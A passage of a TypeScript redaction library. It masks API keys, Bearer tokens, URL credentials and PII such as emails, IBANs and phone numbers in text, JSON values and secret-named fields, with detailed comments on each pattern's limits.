  for (const [ph, n] of before) lost += Math.max(0, n - (after.get(ph) ?? 0));
  if (lost > 0) return lost;
  for (const [ph, n] of count(answer)) lost += Math.max(0, n - (literal.get(ph) ?? 0));
  return lost;
}

// ---- known keys -------------------------------------------------------------------------

/** Mask `redactKeys` writes for a key and for a Bearer token. The value both sources used, so a
 *  consumer's output stays the same (CORE-META-21). */
export const DEFAULT_KEY_MASK = "••••";
/** A key shorter than this is ignored: as a substring it would shred ordinary words and make the
 *  message unreadable — a real token is always longer. */
const MIN_KEY_LENGTH = 8;
/** Catches keys configured nowhere (a header echoed back by a gateway). The `i` flag and the 8-character floor are the
 *  sources' (`Bearer xyz789abcdef` is redacted). */
const BEARER_ECHO = /(Bearer\s+)[A-Za-z0-9._~+/-]{8,}=*/gi;

export interface RedactKeysOptions {
  /** Replaces a key and a Bearer token. Default {@link DEFAULT_KEY_MASK}. Inserted literally. */
  mask?: string;
}

/** The strings to look for, longest first. Two per key: the raw form (for unserialised text) AND the form
 *  JSON.stringify writes (a key with `"`, `\` or a line break stands there escaped, and the raw search would never
 *  find it — the JSON stays valid and the key goes to disk). Neither replaces the other: JSON.stringify does not
 *  escape non-ASCII (umlauts, CJK, emoji), so there only the raw form carries. Longest first so a key that is a
 *  prefix of another cannot leave the rest of the longer one standing (measured: `••••-SECRETSUFFIX99`). */
function keyNeedles(keys: readonly (string | undefined)[]): string[] {
  const needles = new Set<string>();
  for (const raw of keys) {
    if (typeof raw !== "string") continue;
    const key = raw.trim();
    if (key.length < MIN_KEY_LENGTH) continue;
    needles.add(key);
    needles.add(JSON.stringify(key).slice(1, -1));
  }
  return [...needles].sort((a, b) => b.length - a.length || (a < b ? -1 : a > b ? 1 : 0));
}

function redactNeedles(text: string, needles: readonly string[], mask: string): string {
  if (text === "") return text;
  // One pass over the text: a sequence of replacements would look for the next key inside the mask just written.
  // A function as replacement: a string would expand `$&` and `$1` in the mask.
  const out = needles.length === 0 ? text : text.replace(new RegExp(needles.map(escapeRegExp).join("|"), "g"), () => mask);
  return out.replace(BEARER_ECHO, (_m, bearer: string) => bearer + mask);
}

/** Blanks every key of `keys` in `text`, and any `Bearer <token>` (the word keeps its spelling and whitespace). A key
 *  is trimmed first; `undefined`, empty and short (< 8) entries are skipped, so a consumer passes
 *  `endpoints.map((e) => e.apiKey)` as it is. Idempotent.
 *
 *  **Limits — what it finds is the key as written, nothing else:** the raw form and the form JSON.stringify writes.
 *  Not found: a key in another encoding (URL-encoded `%2F`, HTML entities, base64 such as `Authorization: Basic …`), in
 *  another case (the match is case-sensitive; only the Bearer word is not), split across two chunks of a stream, or
 *  altered by a gateway before it echoes it. The Bearer rule is the net for the usual echo, not for these. A consumer that
 *  writes an error body or a trace to disk redacts the WHOLE text it writes, once, at the last step before the write. */
export function redactKeys(text: string, keys: readonly (string | undefined)[], opts: RedactKeysOptions = {}): string {
  return redactNeedles(text, keyNeedles(keys), opts.mask ?? DEFAULT_KEY_MASK);
}

/** {@link redactKeys} over a whole value, through its serialisation instead of field by field: the list of fields
 *  to keep up would be exactly the bookkeeping that goes stale with the next new field. Returns a JSON COPY of the
 *  value (`undefined` properties and functions fall away, a `Date` becomes text), the input is not mutated.
 *
 *  **Throws** on a circular reference, a BigInt and a top-level `undefined` or function — fail closed, on purpose: nothing
 *  is written rather than something that was not redacted. The CALLER catches (llm-lab's trace store does;
 *  vault-crews' run-state write has no `try` around it and needs one). Property names are redacted like values. */
export function redactKeysInValue<T>(value: T, keys: readonly (string | undefined)[], opts: RedactKeysOptions = {}): T {
  const json = JSON.stringify(value) as string | undefined;
  if (json === undefined) throw new TypeError("redactKeysInValue: the value has no JSON form (undefined, function or symbol)");
  // The mask lands inside JSON text: in its escaped form, so that a quote in it cannot break the structure.
  const mask = JSON.stringify(opts.mask ?? DEFAULT_KEY_MASK).slice(1, -1);
  return JSON.parse(redactNeedles(json, keyNeedles(keys), mask)) as T;
}

// ---- credentials in addresses --------------------------------------------------------------
// Lifted (Welle 47) out of llm-endpoint-manager `core/cli-view.ts` (publicUrl, publicLabel, addressSecrets), settings-assistant
// `core/cli-view.ts` (the text rules) and anysource-sideloader `core/address.ts` (strip mode). Two questions, two answers: a
// TEXT that names addresses is rewritten where a credential stands ({@link redactUrlCredentials}); an ADDRESS that is shown is
// rebuilt from the parts that may show ({@link publicUrl}), and in doubt nothing of it shows.

// Userinfo in running text: behind `//` up to the last `@` before the authority ends (`/`, `?`, `#`, whitespace). `"<>` and
// the backtick end it too: none can stand unencoded in a URL, and without that compact JSON (`"http://localhost:1","m":"a@b"`)
// is eaten as userinfo. Linear: the run holds no `/`, so the runs tried from different `//` do not overlap.
const USERINFO = /(\/\/)[^\s/?#"<>`]+@/g;
// `name=value` behind `?`, `&` or `#`. A value ends before a `?` that starts another `name=` (`?next=/a?token=…`, a doubled query),
// else a `?` belongs to it. Linear: no run holds `&` or `#`, and the look behind a `?` ends at the next `?`.
const QUERY_PAIR = /([?&#])([^?&#=\s]+)=((?:[^?&#\s"<>`]|\?(?![^?&#=\s]*=))+)/g;
const SECRET_QUERY_NAME = /key|token|secret|pass|pwd|sig|cred|jwt|bearer|sess(ion)?[_-]?id/i;

const secretQueryName = (name: string): boolean => SECRET_QUERY_NAME.test(name) || AUTH.test(name.toLowerCase());

export interface UrlCredentialOptions {
  /** `replace` (default): `[redacted]` stands where the userinfo or a secret value was. `strip`: the userinfo goes together with
   *  its `@`, a secret parameter keeps its name with an empty value. */
  mode?: "replace" | "strip";
}

/**
 * A text without the credentials in the addresses it names: userinfo (`user:password@`, also a token alone, `token@host`) and
 * the values of query and fragment parameters with a secret-looking name (`api_key`, `token`, `sig`, `X-Amz-Credential`, `auth`
 * but not `author`). Everything else stays byte for byte; idempotent.
 *
 * **Limits:** it reads an address behind `//` only (`user:pw@host` without a scheme stays, and so does one whose slashes are
 * JSON-escaped, `\\/\\/`). A password with an unencoded `/`,
 * `?`, `#`, whitespace, `"`, `<`, `>` or backtick is not read; for an address of its own use {@link publicUrl}. A secret in the
 * PATH, under a harmless parameter name, in a parameter separated by `;` or with an encoded name stays. Keys and tokens of
 * known shapes are the business of {@link redactText}: apply both, `redactText` first.
 */
export function redactUrlCredentials(text: string, opts: UrlCredentialOptions = {}): string {
  const strip = opts.mode === "strip";
  return text
    .replace(USERINFO, strip ? "$1" : "$1[redacted]@")
    .replace(QUERY_PAIR, (hit, lead: string, name: string) => (secretQueryName(name) ? `${lead}${name}=${strip ? "" : "[redacted]"}` : hit));
}

/** What {@link publicUrl} shows in place of an address it cannot take apart for certain. */
export const HIDDEN_ADDRESS = "(address not shown)";
/** A path piece longer than this can be the key of a gateway; base paths of providers are short words. */
const PATH_PART_MAX = 24;
// A `\` or `%` in the authority is read differently by different parsers: hidden. Inside `[…]` a `%` is an IPv6 zone.
const HOST_AND_PORT = /^(\[[0-9a-fA-F:.]*(?:%[A-Za-z0-9._~%-]+)?\]|[^:@[\]\s\\%]*)(:\d*)?$/;

export interface PublicUrl {
  url: string;
  /** Something was left out: credentials, query, fragment, a long or key-shaped path piece, or the whole address. */
  trimmed: boolean;
}

function splitScheme(raw: string): [scheme: string, rest: string] {
  const m = /^((?:[a-z][a-z0-9+.-]*:)?\/\/)([\s\S]*)$/i.exec(raw.trim());
  return m ? [m[1] ?? "", m[2] ?? ""] : ["", raw.trim()];
}

/**
 * ONE address as it may be shown: scheme, host, port and short path pieces. Userinfo, query and fragment always go; a path
 * piece longer than 24 characters or shaped like a key becomes `…`. In doubt nothing shows ({@link HIDDEN_ADDRESS} behind the
 * scheme): an `@` behind the first `/`, `?`, `#` or `\\` can be a password with special characters, and so can a host that is none.
 *
 * **Limits:** a short secret in the path without a known shape shows. `user:12345` with no `@` cannot be told from host and port.
 */
export function publicUrl(raw: string): PublicUrl {
  const [scheme, rest] = splitScheme(raw);
  // A `\\` ends the authority for a browser (WHATWG), so it ends it here too; what stands behind one is never shown.
  const end = rest.search(/[/?#\\]/);
  let authority = end < 0 ? rest : rest.slice(0, end);
  const tail = end < 0 ? "" : rest.slice(end);
  const hidden: PublicUrl = { url: `${scheme}${HIDDEN_ADDRESS}`, trimmed: true };
  if (tail.includes("@") || tail.includes("\\")) return hidden;
  let trimmed = false;
  const at = authority.lastIndexOf("@");
  if (at >= 0) {
    authority = authority.slice(at + 1);
    trimmed = true;
  }
  if (!HOST_AND_PORT.test(authority) || redactText(authority).count > 0) return hidden;
  const cut = tail.search(/[?#]/);
  if (cut >= 0) trimmed = true;
  const path = (cut < 0 ? tail : tail.slice(0, cut))
    .split("/")
    .map((part) => {
      if (part.length <= PATH_PART_MAX && redactText(part).count === 0) return part;
      trimmed = true;
      return "…";
    })
    .join("/");
  return { url: `${scheme}${authority}${path}`, trimmed };
}

/** A label that looks like an address (a label left empty often falls back to the raw address) goes the way of
 *  {@link publicUrl}; every other label stays. */
export function publicLabel(label: string): string {
  return label.includes("://") || label.startsWith("//") || /:[^\s:]*@/.test(label) ? publicUrl(label).url : label;
}

function decoded(text: string): string {
  try {
    return decodeURIComponent(text);
  } catch {
    return text;
  }
}

/**
 * The strings in an address that are credentials, to hand to {@link redactKeys} so that an echo of them (a model name, an error
 * of a server) is masked: userinfo, password, the user when the password is empty or `x-oauth-basic` (there the user IS the
 * token), every query value, fragment values with a name; each also percent-decoded when that differs. No duplicates, no empty
 * ones. `redactKeys` passes over entries shorter than 8 characters.
 */
export function urlSecrets(url: string): string[] {
  const [, rest] = splitScheme(url);
  const authority = rest.split(/[/?#]/)[0] ?? "";
  let at = authority.lastIndexOf("@");
  // A password with an unencoded `/`, `?` or `#` ends the authority early; what stands there then is no host and port.
  if (at < 0 && !HOST_AND_PORT.test(authority)) at = rest.lastIndexOf("@");
  const userinfo = at < 0 ? "" : rest.slice(0, at);
  const colon = userinfo.indexOf(":");
  const password = colon < 0 ? "" : userinfo.slice(colon + 1);
  const user = colon >= 0 && (password === "" || password === "x-oauth-basic") ? userinfo.slice(0, colon) : "";
  const hash = rest.indexOf("#");
  const query = (hash < 0 ? rest : rest.slice(0, hash)).split("?").slice(1).join("?");
  const fragment = hash < 0 ? "" : rest.slice(hash + 1);
  const value = (pair: string): string => pair.slice(pair.indexOf("=") + 1);
  const found = [userinfo, password, user, ...query.split("&").map(value), ...fragment.split("&").filter((p) => p.includes("=")).map(value)];
  return [...new Set(found.flatMap((s) => [s, decoded(s)]))].filter((s) => s !== "");
}

// ---- PII with stable numbering ------------------------------------------------------------

export type PiiLabel = "EMAIL" | "IBAN" | "PHONE" | "URLCRED" | "CUSTOM";

// The patterns of llm-lab/src/core/redact_pii.ts, in meaning unchanged except IBAN and URLCRED (a differential test pins that). URLCRED (Welle 47) reads
// every userinfo, a token alone too (`//token@host`); llm-lab's read `user:password@` only. The EMAIL pattern
// has a lead more (the character in front, group 1, kept; the hit is group 2): without it every start inside a long
// run of local-part characters scans to the end of the run, quadratic; the leftmost start of a run is the only one that
// can succeed, so the matches are the same. It was a lookbehind up to 0.58.0, see `LEAD_RULES`.
//
// IBAN carries a lead too, but there it CHANGES what is read (Welle 36, kp2c; same cause as the secret rules of 0.79.1): llm-lab's `\b` before the two
// capitals is no boundary after a word character, so `iban_DE89370400440532013000` kept its `DE` and the digits went as a PHONE by accident, no IBAN
// label. The lead (the character in front, kept) is read as: the start, or anything that is NOT a capital letter and NOT a digit. So a hit now also starts
// behind `_` and behind a lowercase letter (`iban_DE89…`, `ibanDE89…`), the places the old pattern could not read, and nowhere else changes (the
// differential test pins that: the texts that differ all have an IBAN-shaped hit behind `_` or a lowercase letter). What it must not cut, and why a
// capital or a digit in front stays unread: the sixteen to thirty characters are then the tail of a longer capital/digit token (an ID, a serial number,
// a base32 or hex string, `ORDER2024DE89…`, `X1DE89…`); reading the tail would blank the middle of a token that is not an IBAN. The closing `\b` stays.
// No lookbehind (iOS Safari before 16.4). Linear: every attempt reads a lead character, two capitals, two digits and at most ~40 more characters.
/** `://name:password@host.example`, name and password whole, replaced as `EMAIL`: that pattern alone starts at the first character an address can hold and ends the search for
 *  `URLCRED`, so of `//erika:geheim!42@host.example` the `erika:geheim!` stayed in clear text. Not a list (`https://example.org,max@example.org`): the name holds only what an
 *  address allows in front of the colon (no apostrophe directly before it: `{'//example.org':'max@example.org'}`), a port with a separator behind it is no password, and the first `@` with a domain behind it ends the hit. Without a scheme in front it is a comment (`//Author:max@example.org`). */
const URL_NAME = `(?:(?:[\\p{L}\\p{M}\\p{N}._~%!$&*+='-]|${WRITTEN_LETTER}){0,128}(?:[\\p{L}\\p{M}\\p{N}._~%!$&*+=-]|${WRITTEN_LETTER}))?`;
const URL_PASSWORD_PART = `(?:[^\\s/?#"<>\`@\\\\]|${WRITTEN_LETTER}|\\\\{1,8}(?![\\\\ntru]))+`;
const URL_EMAIL_RE = new RegExp(
  `(:\\/\\/)(${URL_NAME}:(?![0-9]{1,5}[^\\p{L}\\p{M}\\p{N}._~%!$&*+=@^-])${URL_PASSWORD_PART}(?:@(?!${MAIL_DOMAIN})${URL_PASSWORD_PART}){0,4}@(?:${MAIL_DOMAIN}))`, "gu");

/** What `URLCRED` took in 0.145.0 of `//name:password@host` when the host or the end of the password is not ASCII and `URL_EMAIL_RE` does not read it (`FIRMA\erika`, `erika@firma.example`, a key
 *  alone): all of it, up to the last `@` that is not part of an address in ASCII. Behind `EMAIL` it is too late since that reads other letters: of `…:geheim!42@bühne.example` it would take the end and leave
 *  the rest. Not when a host of its own stands there and a whole address behind a separator or the line break of a JSON string (`//example.org,max@bühne.example`); a comma alone is no list
 *  (`//erika.muster,geheim!42@bühne.example`). */
const URL_CRED_RE = new RegExp(
  `\\/\\/(?![\\p{L}\\p{M}\\p{N}.-]+\\.[\\p{L}\\p{M}]{2,}(?::[0-9]{1,5})?(?:[,;|&)\\]}'][,;|&()\\[\\]{}':]{0,7}|(?:\\\\{1,8}[nrt]){1,8})(?:${MAIL_ADDRESS}))[^\\s/?#"<>\`]*(?:(?![A-Za-z0-9._%+-])[^\\s/?#"<>\`]@|[^\\s/?#"<>\`]@(?![A-Za-z0-9.-]+\\.[A-Za-z]{2}))`, "gu");

/** The four patterns of {@link createPiiRedactor}, shared (additive export, Welle 36, kp2d) with `pii-detect`, which reads the same shapes and adds the checks (IBAN check
 *  digits, phone normalisation). The regular expressions are GLOBAL and so carry `lastIndex`: copy one (`new RegExp(re.source, re.flags)`) before you run it. EMAIL and IBAN
 *  have a lead group (the character in front, group 1) and the hit as group 2. */
export const PII_PATTERNS: readonly (readonly [Exclude<PiiLabel, "CUSTOM">, RegExp])[] = [
  ["EMAIL", new RegExp(MAIL_SRC, "gu")],
  ["IBAN", /(^|[^A-Z0-9])([A-Z]{2}\d{2}(?:[ ]?[A-Za-z0-9]{4}){2,7}(?:[ ]?[A-Za-z0-9]{1,4})?\b)/g],
  // PHONE: an area code of up to six digits (`033056/75226`); the second form is a number in groups of two (`030 12 34 56`), only with an area code of `0` and two digits or more, or `+`, in front, three to
  // seven groups, and only where no further digit follows, so that a hit of the first form is never cut. The bound keeps the scan linear.
  ["PHONE", /(?:\+\d{1,3}[ /-]?)?(?:\(?\d{2,6}\)?[ /-]?)\d{3,}(?:[ -]?\d{2,})+|(?:\+\d{1,3}[ /-]?\(?\d{1,5}\)?|\(?\b0\d{2,5}\)?)[ /-]\d{2}(?:[ -]\d{2}){2,6}(?![ /)-]?\d)/g],
  ["URLCRED", /\/\/[^\s/?#"<>`]+@/g],
];

export interface PiiRedactorOptions {
  /** Terms of the caller (names, project words), replaced as `CUSTOM`. Trimmed; empty and duplicate ones dropped; the
   *  longest first, so a term that is a prefix of another does not cut it. Case-sensitive. */
  extra?: readonly string[];
  /** The placeholder for the `n`-th distinct value of `label`. Default `[LABEL_n]` (`[EMAIL_1]`). */
  format?: (label: PiiLabel, n: number) => string;
}

export interface PiiRedactor {
  /** Replaces the PII in `text`. The same value gets the same placeholder in EVERY call of this redactor — an address
   *  in the prompt, in the answer and in a correction text all read `[EMAIL_1]`; two separate runs could not promise
   *  that. Numbering is per label, from 1. */
  text(text: string): string;
}

/** A redactor with ONE set of placeholders over everything that runs through it. Hand it the text fields of a record
 *  (never the serialised record: ids, timestamps and latencies are digit groups the phone pattern would hit and
 *  damage unnoticed). Order: EMAIL, IBAN, PHONE, URLCRED, then the extra terms, each over the result of the one before —
 *  so an extra term that occurs inside a placeholder (`EMAIL`) corrupts it; choose terms that cannot, and credentials in a
 *  URL with a dotted host (`https://user:pw@host.example`) are taken as one e-mail address (`https://[EMAIL_1]`) before
 *  URLCRED sees them (the original and 0.145.0 kept the name, and the password up to a character no address can hold).
 *  Limit: where the name is an e-mail address itself (`https://name@firma.example:word!42@host.example`) the password stays up to such a character; run {@link redactText} over the text first.
 *
 *  Placeholders are not restorable: this is for data that leaves for good (traces, datasets). For text whose answer is
 *  written back use {@link createRedactionSession}. Origin: llm-lab `createPiiRedactor`; the record wrapper
 *  (`TraceRecord`) stays there. */
export function createPiiRedactor(opts: PiiRedactorOptions = {}): PiiRedactor {
  const format = opts.format ?? ((label: PiiLabel, n: number): string => `[${label}_${n}]`);
  const seenByLabel = new Map<PiiLabel, Map<string, string>>();
  const seenFor = (label: PiiLabel): Map<string, string> => {
    const seen = seenByLabel.get(label);
    if (seen) return seen;
    const created = new Map<string, string>();
    seenByLabel.set(label, created);
    return created;
  };
  const customs = [...new Set((opts.extra ?? []).map((t) => t.trim()).filter((t) => t !== ""))].sort((a, b) => b.length - a.length);
  const customRe = customs.length > 0 ? new RegExp(customs.map(escapeRegExp).join("|"), "g") : null;

  const replaceAll = (text: string, label: PiiLabel, re: RegExp): string => {
    const seen = seenFor(label);
    const token = (hit: string): string => {
      const known = seen.get(hit);
      if (known !== undefined) return known;
      const created = format(label, seen.size + 1);
      seen.set(hit, created);
      return created;
    };
    return label === "EMAIL" || label === "IBAN" ? text.replace(re, (_m, lead: string, hit: string) => lead + token(hit)) : text.replace(re, token);
  };

  return {
    text(text: string): string {
      if (text === "") return text;
      let out = replaceAll(replaceAll(text, "EMAIL", URL_EMAIL_RE), "URLCRED", URL_CRED_RE);
      for (const [label, re] of PII_PATTERNS) out = replaceAll(out, label, re);
      return customRe ? replaceAll(out, "CUSTOM", customRe) : out;
    },
  };
}

// ---- fields -----------------------------------------------------------------------------

export type Json = null | boolean | number | string | Json[] | { [key: string]: Json };

function isJsonObject(v: unknown): v is { [k: string]: Json } {
  return typeof v === "object" && v !== null && !Array.isArray(v);
}

function getAt(root: Json | null, path: readonly string[]): Json | undefined {
  let cur: Json | undefined = root ?? undefined;
  for (const seg of path) {
    if (!isJsonObject(cur) || !Object.prototype.hasOwnProperty.call(cur, seg)) return undefined;
    cur = cur[seg];
  }
  return cur;
}

const NAME_PATTERNS = ["apikey", "api_key", "api-key", "token", "secret", "password", "credential", "cookie", "email"];
// "author" bleibt frei, "authorization"/"authorize" nicht: `auth` zählt, außer vor "or" ohne folgendes "iz" (Review 2026-10-03, authorization-Fall).
const AUTH = /auth(?!or(?!iz))/;
/** Placeholder `redactFields` writes in place of a secret value. */
export const REDACTED = "🔒";

/** Spec § 11: Teilstring im kleingeschriebenen Namen. Allein nie ausreichend — siehe isSecretValue. */
export function isSecretName(name: string): boolean {
  const l = name.toLowerCase();
  return AUTH.test(l) || NAME_PATTERNS.some((p) => l.includes(p));
}

/** Name passt UND Wert ist nicht-leerer Text oder Objekt/Liste (ganzer Teilbaum). */
export function isSecretValue(name: string, value: Json | undefined): boolean {
  if (value === undefined || value === null || !isSecretName(name)) return false;
  if (typeof value === "string") return value.length > 0;
  return typeof value === "object";
}

/** Ein Pfad ist geheim, wenn irgendein Abschnitt auf dem Weg ein geheimer Wert ist. */
export function isSecretPath(root: Json | null, path: readonly string[]): boolean {
  for (let i = 0; i < path.length; i++) {
    const seg = path[i];
    if (seg !== undefined && isSecretValue(seg, getAt(root, path.slice(0, i + 1)))) return true;
  }
  return false;
}

/** Options of {@link redactFields}. */
export interface RedactFieldsOptions {
  /** Text rules applied to EVERY string leaf that the name rule did not already blank (a key in a field with an innocent name: a description,
   *  a note, a template; `key_sk-proj-…`, `my_AKIA…`, `x_Bearer …`). Pass {@link SECRET_REDACT_RULES} for the secret patterns of the kit; absent = names only
   *  (the old behaviour). The rules are the caller's: a `user-regex` rule over foreign text is the caller's cost to bound, each leaf is scanned once. */
  text?: RedactRules;
}

/** `name`, or `name#2`, `name#3` … when `obj` already owns it: two names that collapse to the same rewritten text must not lose a value. */
function uniqueName(obj: object, name: string): string {
  if (!Object.prototype.hasOwnProperty.call(obj, name)) return name;
  for (let i = 2; ; i++) {
    const n = `${name}#${i}`;
    if (!Object.prototype.hasOwnProperty.call(obj, n)) return n;
  }
}

/** Copy of `value` with every secret value replaced by {@link REDACTED}; `redacted` lists the
 *  dotted paths replaced. The input is not mutated.
 *
 *  With `opts.text` the string leaves are scanned as well (Welle 40, order of settings-assistant `redact-values.ts`, which carried this walk locally):
 *  a leaf with at least one hit is rewritten by {@link redactText} and its path is reported. `redacted` lists the NAME hits first, then the TEXT hits,
 *  each in walk order. A path appears once: a leaf blanked by name is {@link REDACTED}, no text rule reads it again. A top-level string reports the path `""`.
 *
 *  Property NAMES (Welle 45): with `opts.text` the name of every property is read by the same rules. A key-shaped name (`sk-proj-…` as the key of a provider
 *  map) is rewritten (`[redacted-token]`); the rewritten name is what the output, the child paths and `redacted` carry, so the original never leaves the
 *  function. Two names that collapse to the same text stay two entries (`name`, `name#2`). A name blanked by the name rule is rewritten the same way when it is key-shaped (`auth_sk-proj-…`). */
export function redactFields(value: Json, opts: RedactFieldsOptions = {}): { value: Json; redacted: string[] } {
  const redacted: string[] = [];
  const textHits: string[] = [];
  const rules = opts.text;
  const walk = (v: Json, path: string[]): Json => {
    if (typeof v === "string") {
      if (!rules) return v;
      const r = redactText(v, rules);
      if (r.count > 0) textHits.push(path.join("."));
      return r.text;
    }
    if (Array.isArray(v)) return v.map((x, i) => walk(x, [...path, String(i)]));
    if (!isJsonObject(v)) return v;
    const out: { [k: string]: Json } = {};
    for (const [k, x] of Object.entries(v)) {
      // Welle 45 (k1): the NAME is text too. A key-shaped property name (`sk-proj-…` as a key of a provider map) is rewritten by the same rules, also when
      // the name rule blanks the value (`auth_sk-proj-…`); the unique rewritten name is what the output, the child paths and the report carry.
      let name = k;
      let nameHit = false;
      if (rules) {
        const r = redactText(k, rules);
        if (r.count > 0) { name = r.text; nameHit = true; }
      }
      const unique = uniqueName(out, name);
      // defineProperty statt Zuweisung: ein geparster Schlüssel "__proto__" bleibt Datum und setzt keinen Prototyp.
      if (isSecretValue(k, x)) { Object.defineProperty(out, unique, { value: REDACTED, enumerable: true, writable: true, configurable: true }); redacted.push([...path, unique].join(".")); continue; }
      if (nameHit) textHits.push([...path, unique].join("."));
      Object.defineProperty(out, unique, { value: walk(x, [...path, unique]), enumerable: true, writable: true, configurable: true });
    }
    return out;
  };
  const result = walk(value, []);
  return { value: result, redacted: [...redacted, ...textHits] };
}
